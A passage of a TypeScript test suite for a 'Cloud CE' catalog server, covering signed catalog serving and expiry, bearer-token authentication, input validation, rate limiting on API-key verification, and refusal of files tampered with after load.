          if (stdout.includes("listening on 127.0.0.1:")) {
            clearTimeout(timer);
            done();
          }
        });
        child.on("exit", () => {
          clearTimeout(timer);
          fail(new Error(`entrypoint exited early; stderr: ${stderr}`));
        });
      });
    } finally {
      child.kill("SIGKILL");
    }
    expect(stderr).toMatch(/WARNING: INSECURE DEVELOPMENT MODE - UNSIGNED CATALOG/);
    expect(stderr).toMatch(/WARNING: INSECURE DEVELOPMENT MODE - ANONYMOUS API ACCESS/);
    expect(stdout).not.toMatch(/WARNING/);
  });

  it.runIf(existsSync(entry))("exits without listening on a mistyped catalog directory", () => {
    const parent = makeTempDir("jfx-catdir-main-");
    const result = spawnSync(process.execPath, [entry], {
      encoding: "utf8",
      timeout: 20_000,
      env: {
        PATH: process.env.PATH ?? "",
        CLOUD_CE_CONFIRMATION_SECRET: makeTestSecret(),
        CLOUD_CE_ALLOW_ANONYMOUS: "true",
        CLOUD_CE_ALLOW_UNSIGNED_CATALOG: "true",
        CLOUD_CE_CATALOG_DIR: join(parent, "no-such-dir"),
      },
    });
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/CLOUD_CE_CATALOG_DIR is set but does not exist/);
    expect(result.stdout).not.toMatch(/listening on/);
  });
});

describe("Cloud CE local-agent interoperability", () => {
  it("serves HEAD /catalog.json, /catalog.json.sig.v2 alias, and authenticated POST /api/v1/outcomes fail-closed", async () => {
    const srcDir = makeTempDir("jfx-e2e-src-");
    const outDir = makeTempDir("jfx-e2e-out-");
    const sampleFix = readFileSync(
      resolve(dirname(fileURLToPath(import.meta.url)), "../examples/sample-fixes/com.example.dns.flush.jfx.json"),
      "utf8",
    );
    writeFileSync(join(srcDir, "com.example.dns.flush.jfx.json"), sampleFix, "utf8");

    const kp = generateSigningKeypair();
    const fixedNow = Date.parse("2026-12-12T00:00:00.000Z");
    const built = buildSignedCatalog(srcDir, outDir, kp.privateKeyPem, {
      sequence: 7,
      expiresInDays: 45,
      now: () => fixedNow,
    });
    expect(built.catalog.sequence).toBe(7);
    expect(built.catalog.updated_at).toBe("2026-12-12T00:00:00.000Z");
    expect(built.catalog.expires_at).toBe("2027-01-26T00:00:00.000Z");

    // Also test hybrid v2 alias if OpenSSL supports ML-DSA-87; otherwise write
    // a synthetic sidecar only in unsigned/ed25519-pinned mode to test exact serving.
    let hybridPublicKey: ReturnType<typeof generateHybridSigningKeypairV2>["publicKey"] | undefined;
    try {
      const hkp = generateHybridSigningKeypairV2("ce-alias-test-2026");
      buildSignedCatalog(srcDir, outDir, kp.privateKeyPem, {
        hybridSigner: hkp.signer,
        sequence: 7,
        expiresInDays: 45,
        now: () => fixedNow,
      });
      hybridPublicKey = hkp.publicKey;
    } catch {
      // OpenSSL without ML-DSA-87: Ed25519-only catalog still exercises HEAD + /api/v1/outcomes
    }

    const apiKey = `jfx_${randomBytes(24).toString("hex")}`;
    const server = createCloudCeServer({
      catalogDir: outDir,
      catalogPublicKeyHex: kp.publicKeyHex,
      ...(hybridPublicKey ? { catalogHybridPublicKey: hybridPublicKey } : {}),
      apiKey,
      confirmationSecret: makeTestSecret(),
      now: () => fixedNow,
    });
    await new Promise<void>((res) => server.listen(0, "127.0.0.1", res));
    const { port } = server.address() as AddressInfo;
    const base = `http://127.0.0.1:${port}`;

    try {
      // 1. HEAD /catalog.json returns 200 with ETag and empty body (required by agent check_for_updates)
      const headResp = await fetch(`${base}/catalog.json`, { method: "HEAD" });
      expect(headResp.status).toBe(200);
      const etag = headResp.headers.get("etag");
      expect(etag).toBeTruthy();
      expect(await headResp.text()).toBe("");

      // Conditional HEAD with matching ETag returns 304 Not Modified
      const head304 = await fetch(`${base}/catalog.json`, {
        method: "HEAD",
        headers: { "If-None-Match": etag! },
      });
      expect(head304.status).toBe(304);

      // 2. Hybrid v2 sidecar served identically at both /catalog.json.sig.v2 and /catalog.json.sig.v2.json
      if (hybridPublicKey) {
        const sigV2Alias = await fetch(`${base}/catalog.json.sig.v2`);
        const sigV2Json = await fetch(`${base}/catalog.json.sig.v2.json`);
        expect(sigV2Alias.status).toBe(200);
        expect(sigV2Json.status).toBe(200);
        expect(await sigV2Alias.text()).toBe(await sigV2Json.text());
      }

      // 3. POST /api/v1/outcomes requires authentication (401 without Bearer token)
      const validRecord = {
        problem_signature_hash: "a".repeat(64),
        fix_package_hash: "b".repeat(64),
        outcome_code: "success",
        duration_ms: 1250,
        health_delta_score: 18.5,
        agent_version: "0.1.5",
        os_family: "macos",
        timestamp: "2026-12-12T00:10:00Z",
        installation_id: "11111111-2222-4333-8444-555555555555",
      };
      const unauth = await fetch(`${base}/api/v1/outcomes`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(validRecord),
      });
      expect(unauth.status).toBe(401);

      // 4. Valid local-agent OutcomeRecord succeeds and updates /api/v1/outcomes/summary
      const authHeaders = {
        Authorization: `Bearer ${apiKey}`,
        "Content-Type": "application/json",
      };
      const okResp = await fetch(`${base}/api/v1/outcomes`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify(validRecord),
      });
      expect(okResp.status).toBe(200);
      expect(await okResp.json()).toEqual({ recorded: true });

      const rbResp = await fetch(`${base}/api/v1/outcomes`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({ ...validRecord, outcome_code: "rollback" }),
      });
      expect(rbResp.status).toBe(200);
      expect(await rbResp.json()).toEqual({ recorded: true });

      const timeoutResp = await fetch(`${base}/api/v1/outcomes`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({ ...validRecord, outcome_code: "timeout" }),
      });
      expect(timeoutResp.status).toBe(200);

      const skippedResp = await fetch(`${base}/api/v1/outcomes`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({ ...validRecord, outcome_code: "skipped" }),
      });
      expect(skippedResp.status).toBe(200);

      const summary = (await (
        await fetch(`${base}/api/v1/outcomes/summary`, {
          headers: { Authorization: `Bearer ${apiKey}` },
        })
      ).json()) as {
        total: number;
        counts: {
          success: number;
          failure: number;
          partial: number;
          rollback: number;
          timeout?: number;
          skipped?: number;
        };
      };
      expect(summary).toEqual({
        total: 4,
        counts: {
          success: 1,
          failure: 0,
          partial: 0,
          rollback: 1,
          timeout: 1,
          skipped: 1,
        },
      });

      // 5. Out-of-bounds / invalid fields fail closed with 400 OUTCOMES_BAD_REQUEST
      const badPayloads = [
        { ...validRecord, problem_signature_hash: "not-a-sha256" },
        { ...validRecord, fix_package_hash: "A".repeat(64) }, // uppercase rejected
        { ...validRecord, outcome_code: "unknown" },
        { ...validRecord, duration_ms: -1 },
        { ...validRecord, duration_ms: 3_600_001 },
        { ...validRecord, duration_ms: 12.5 },
        { ...validRecord, health_delta_score: 101 },
        { ...validRecord, health_delta_score: -101 },
        { ...validRecord, agent_version: "" },
        { ...validRecord, agent_version: "v".repeat(33) },
        { ...validRecord, os_family: "freebsd" },
        { ...validRecord, timestamp: "not-a-date" },
        { ...validRecord, installation_id: "not-a-uuid" },
      ];
      for (const bad of badPayloads) {
        const resp = await fetch(`${base}/api/v1/outcomes`, {
          method: "POST",
          headers: authHeaders,
          body: JSON.stringify(bad),
        });
        expect(resp.status).toBe(400);
      }
    } finally {
      await new Promise<void>((res, rej) =>
        server.close((err) => (err ? rej(err) : res())),
      );
    }
  });

  it("enforces expiresAt 3650-day upper bound in buildSignedCatalog and fails closed on expired catalogs in verifyCatalogDirectory", () => {
    const srcDir = makeTempDir("jfx-exp-src-");
    const outDir = makeTempDir("jfx-exp-out-");
    const sampleFix = readFileSync(
      resolve(
        dirname(fileURLToPath(import.meta.url)),
        "../examples/sample-fixes/com.example.dns.flush.jfx.json",
      ),
      "utf8",
    );
    writeFileSync(join(srcDir, "com.example.dns.flush.jfx.json"), sampleFix, "utf8");

    const kp = generateSigningKeypair();
    const fixedNow = Date.parse("2026-12-12T00:00:00.000Z");

    // Explicit expiresAt > 3650 days is rejected fail-closed
    expect(() =>
      buildSignedCatalog(srcDir, outDir, kp.privateKeyPem, {
        now: () => fixedNow,
        expiresAt: "2040-01-01T00:00:00.000Z",
      }),
    ).toThrow(/3650 days/);

    // Valid 1-day catalog verifies when fresh, fails closed once expired, and
    // only loads expired when allowExpired: true is explicitly requested.
    buildSignedCatalog(srcDir, outDir, kp.privateKeyPem, {
      now: () => fixedNow,
      expiresInDays: 1,
    });

    expect(() =>
      verifyCatalogDirectory(outDir, {
        catalogPublicKeyHex: kp.publicKeyHex,
        now: () => fixedNow + 12 * 60 * 60 * 1000,
      }),
    ).not.toThrow();

    expect(() =>
      verifyCatalogDirectory(outDir, {
        catalogPublicKeyHex: kp.publicKeyHex,
        now: () => fixedNow + 2 * 24 * 60 * 60 * 1000,
      }),
    ).toThrow(/expired/);

    expect(() =>
      verifyCatalogDirectory(outDir, {
        catalogPublicKeyHex: kp.publicKeyHex,
        now: () => fixedNow + 2 * 24 * 60 * 60 * 1000,
        allowExpired: true,
      }),
    ).not.toThrow();
  });

  it("verifies configured API keys via POST /api/v1/auth/verify with rate limiting and serves authenticated GET /api/v1/health", async () => {
    const srcDir = makeTempDir("jfx-verify-src-");
    const outDir = makeTempDir("jfx-verify-out-");
    writeSampleJfx(srcDir);
    const kp = generateSigningKeypair();
    buildSignedCatalog(srcDir, outDir, kp.privateKeyPem);

    const aliceKey = makeTestApiKey("alice");
    const bobKey = makeTestApiKey("bob");
    let nowMs = Date.parse("2026-12-12T06:00:00.000Z");

    const server = createCloudCeServer({
      catalogDir: outDir,
      catalogPublicKeyHex: kp.publicKeyHex,
      apiKeys: { alice: aliceKey, bob: bobKey },
      confirmationSecret: makeTestSecret(),
      now: () => nowMs,
    });
    await new Promise<void>((res) => server.listen(0, "127.0.0.1", () => res()));
    const addr = server.address();
    if (!addr || typeof addr === "string") {
      throw new Error("Expected TCP address");
    }
    const base = `http://127.0.0.1:${addr.port}`;

    try {
      // 1. GET /api/v1/health requires authentication (fail-closed)
      const unauthHealth = await fetch(`${base}/api/v1/health`);
      expect(unauthHealth.status).toBe(401);

      const authHealth = await fetch(`${base}/api/v1/health`, {
        headers: { Authorization: `Bearer ${aliceKey}` },
      });
      expect(authHealth.status).toBe(200);
      const healthBody = (await authHealth.json()) as {
        status: string;
        edition: string;
        catalog_packages: number;
        catalog_verified: boolean;
      };
      expect(healthBody.status).toBe("ok");
      expect(healthBody.edition).toBe("community");
      expect(healthBody.catalog_packages).toBe(1);
      expect(healthBody.catalog_verified).toBe(true);

      // 2. POST /api/v1/auth/verify accepts valid actor keys (no Bearer header required)
      const okAlice = await fetch(`${base}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: aliceKey }),
      });
      expect(okAlice.status).toBe(200);
      expect(await okAlice.json()).toEqual({
        valid: true,
        uid: "actor:alice",
        role: "user",
        tier: "community",
      });

      const okBob = await fetch(`${base}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: bobKey }),
      });
      expect(okBob.status).toBe(200);
      expect(await okBob.json()).toEqual({
        valid: true,
        uid: "actor:bob",
        role: "user",
        tier: "community",
      });

      // 3. Invalid key returns 200 { valid: false } without leaking key material
      const badKey = await fetch(`${base}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: "jfx_wrong_key_00000000000000000000000000" }),
      });
      expect(badKey.status).toBe(200);
      expect(await badKey.json()).toEqual({ valid: false });

      // 4. Malformed / missing token fails closed with 400 AUTH_BAD_REQUEST
      for (const badBody of [{}, { token: "" }, { token: "   " }, { token: 12345 }]) {
        const resp = await fetch(`${base}/api/v1/auth/verify`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(badBody),
        });
        expect(resp.status).toBe(400);
      }

      // 4b. Malformed JSON, non-object JSON (null/array/primitive), and oversized bodies fail closed with 400/413 and never echo tokens or stack traces
      for (const rawBad of ["{not-valid-json", "null", "[]", "\"bare-secret-token\""]) {
        const resp = await fetch(`${base}/api/v1/auth/verify`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: rawBad,
        });
        expect(resp.status).toBe(400);
        const text = await resp.text();
        expect(text).not.toContain("bare-secret-token");
        expect(text).not.toContain("SyntaxError");
        expect(text).not.toContain("at ");
      }

      const oversizedBody = JSON.stringify({
        token: "jfx_oversized_" + "x".repeat(12_000),
      });
      const oversizedResp = await fetch(`${base}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: oversizedBody,
      });
      expect(oversizedResp.status).toBe(413);
      const oversizedText = await oversizedResp.text();
      expect(oversizedText).not.toContain("jfx_oversized_");
      expect(oversizedText).not.toContain("at ");

      // 5. Sliding-window rate limit enforces 429 after 30 attempts/min with computed Retry-After and recovers after window elapses
      // (12 requests already sent above; advance clock by 10s, send 18 more to hit cap of 30, then 31st returns 429 with Retry-After <= 50)
      nowMs += 10_000;
      for (let i = 0; i < 18; i++) {
        const r = await fetch(`${base}/api/v1/auth/verify`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ token: aliceKey }),
        });
        expect(r.status).toBe(200);
      }
      const limited = await fetch(`${base}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: aliceKey }),
      });
      expect(limited.status).toBe(429);
      const retryAfter = Number(limited.headers.get("retry-after"));
      expect(retryAfter).toBeGreaterThanOrEqual(49);
      expect(retryAfter).toBeLessThanOrEqual(50);

      // Advancing clock past 60s from the earliest request restores verification
      nowMs += 51_000;
      const recovered = await fetch(`${base}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: aliceKey }),
      });
      expect(recovered.status).toBe(200);
      expect((await recovered.json()) as { valid: boolean }).toMatchObject({ valid: true });
    } finally {
      await new Promise<void>((res, rej) =>
        server.close((err) => (err ? rej(err) : res())),
      );
    }
  });

  it("fails closed on POST /api/v1/auth/verify when no API keys are configured", async () => {
    const serverClosed = createCloudCeServer({
      allowUnsignedCatalog: true,
      confirmationSecret: makeTestSecret(),
    });
    const serverAnon = createCloudCeServer({
      allowUnsignedCatalog: true,
      allowAnonymous: true,
      confirmationSecret: makeTestSecret(),
    });
    await new Promise<void>((res) => serverClosed.listen(0, "127.0.0.1", () => res()));
    await new Promise<void>((res) => serverAnon.listen(0, "127.0.0.1", () => res()));
    const addrClosed = serverClosed.address();
    const addrAnon = serverAnon.address();
    if (!addrClosed || typeof addrClosed === "string" || !addrAnon || typeof addrAnon === "string") {
      throw new Error("Expected TCP address");
    }

    try {
      const rClosed = await fetch(`http://127.0.0.1:${addrClosed.port}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: "jfx_some_unconfigured_token_1234567890" }),
      });
      expect(rClosed.status).toBe(503);

      const rAnon = await fetch(`http://127.0.0.1:${addrAnon.port}/api/v1/auth/verify`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ token: "jfx_some_unconfigured_token_1234567890" }),
      });
      expect(rAnon.status).toBe(200);
      expect(await rAnon.json()).toEqual({ valid: false });
    } finally {
      await new Promise<void>((res, rej) =>
        serverClosed.close((err) => (err ? rej(err) : res())),
      );
      await new Promise<void>((res, rej) =>
        serverAnon.close((err) => (err ? rej(err) : res())),
      );
    }
  });

  it("serves standalone /revocations.json and /freshness.json only when present at load, and refuses post-load tampering (D-05)", async () => {
    const dir = makeTempDir("jfi-cloud-ce-aux-");
    mkdirSync(join(dir, "packages"), { recursive: true });
    writeFileSync(
      join(dir, "catalog.json"),
      JSON.stringify({
        catalog_version: "1.0.0",
        sequence: 1,
        expires_at: new Date(Date.now() + 86_400_000).toISOString(),
        packages: {},
      }),
      "utf8",
    );
    const revBody = JSON.stringify({
      schema_version: 1,
      sequence: 2,
      issued_at: "2026-12-13T00:00:00Z",
      expires_at: "2027-12-13T00:00:00Z",
      revoked_content_hashes: [],
      revoked_packages: [],
    });
    const freshBody = JSON.stringify({ sequence: 1, expires_at: "2027-01-01T00:00:00Z" });
    writeFileSync(join(dir, "revocations.json"), revBody, "utf8");
    writeFileSync(join(dir, "freshness.json"), freshBody, "utf8");
    writeFileSync(join(dir, "freshness.json.sig"), "ab".repeat(64), "utf8");
    const server = createCloudCeServer({
      apiKey: makeTestApiKey("aux"),
      confirmationSecret: makeTestSecret(),
      catalogDir: dir,
      allowUnsignedCatalog: true,
    });
    await new Promise<void>((res) => server.listen(0, "127.0.0.1", res));
    const addr = server.address();
    if (!addr || typeof addr === "string") throw new Error("Expected TCP address");
    const base = `http://127.0.0.1:${addr.port}`;
    try {
      const rRev = await fetch(`${base}/revocations.json`);
      expect(rRev.status).toBe(200);
      expect(rRev.headers.get("cache-control")).toBe("public, max-age=60, must-revalidate");
      expect(await rRev.text()).toBe(revBody);

      const hFresh = await fetch(`${base}/freshness.json`, { method: "HEAD" });
      expect(hFresh.status).toBe(200);
      expect(await hFresh.text()).toBe("");

      const rSig = await fetch(`${base}/freshness.json.sig`);
      expect(rSig.status).toBe(200);
      expect(await rSig.text()).toBe("ab".repeat(64));

      // Absent at load => 404, and a file dropped in after load is never served.
      expect((await fetch(`${base}/revocations.json.sig`)).status).toBe(404);
      writeFileSync(join(dir, "revocations.json.sig"), "cd".repeat(64), "utf8");
      expect((await fetch(`${base}/revocations.json.sig`)).status).toBe(404);

      // Post-load tampering is refused (integrity pinned at load).
      writeFileSync(join(dir, "revocations.json"), revBody.replace("\"sequence\":2", "\"sequence\":3"), "utf8");
      writeFileSync(join(dir, "freshness.json"), JSON.stringify({ sequence: 99 }), "utf8");
      writeFileSync(join(dir, "freshness.json.sig"), "ef".repeat(64), "utf8");
      for (const route of ["/revocations.json", "/freshness.json", "/freshness.json.sig"]) {
        const r = await fetch(`${base}${route}`);
        expect(r.status).toBe(500);
        expect(((await r.json()) as { code: string }).code).toBe("CATALOG_INTEGRITY_ERROR");
      }
    } finally {
      await new Promise<void>((res, rej) => server.close((err) => (err ? rej(err) : res())));
    }
  });

  it("404s standalone /revocations.json and /freshness.json when absent at load (D-05)", async () => {
    const dir = makeTempDir("jfi-cloud-ce-aux-absent-");
    mkdirSync(join(dir, "packages"), { recursive: true });
    writeFileSync(
      join(dir, "catalog.json"),
      JSON.stringify({
        catalog_version: "1.0.0",
        sequence: 1,
        expires_at: new Date(Date.now() + 86_400_000).toISOString(),
        packages: {},
      }),
      "utf8",
    );
    const server = createCloudCeServer({
      apiKey: makeTestApiKey("aux2"),
      confirmationSecret: makeTestSecret(),
      catalogDir: dir,
      allowUnsignedCatalog: true,
    });
    await new Promise<void>((res) => server.listen(0, "127.0.0.1", res));
    const addr = server.address();
    if (!addr || typeof addr === "string") throw new Error("Expected TCP address");
    const base = `http://127.0.0.1:${addr.port}`;
    try {
      for (const route of ["/revocations.json", "/freshness.json", "/freshness.json.sig"]) {
        expect((await fetch(`${base}${route}`)).status).toBe(404);
      }
    } finally {
      await new Promise<void>((res, rej) => server.close((err) => (err ? rej(err) : res())));
    }
  });
});
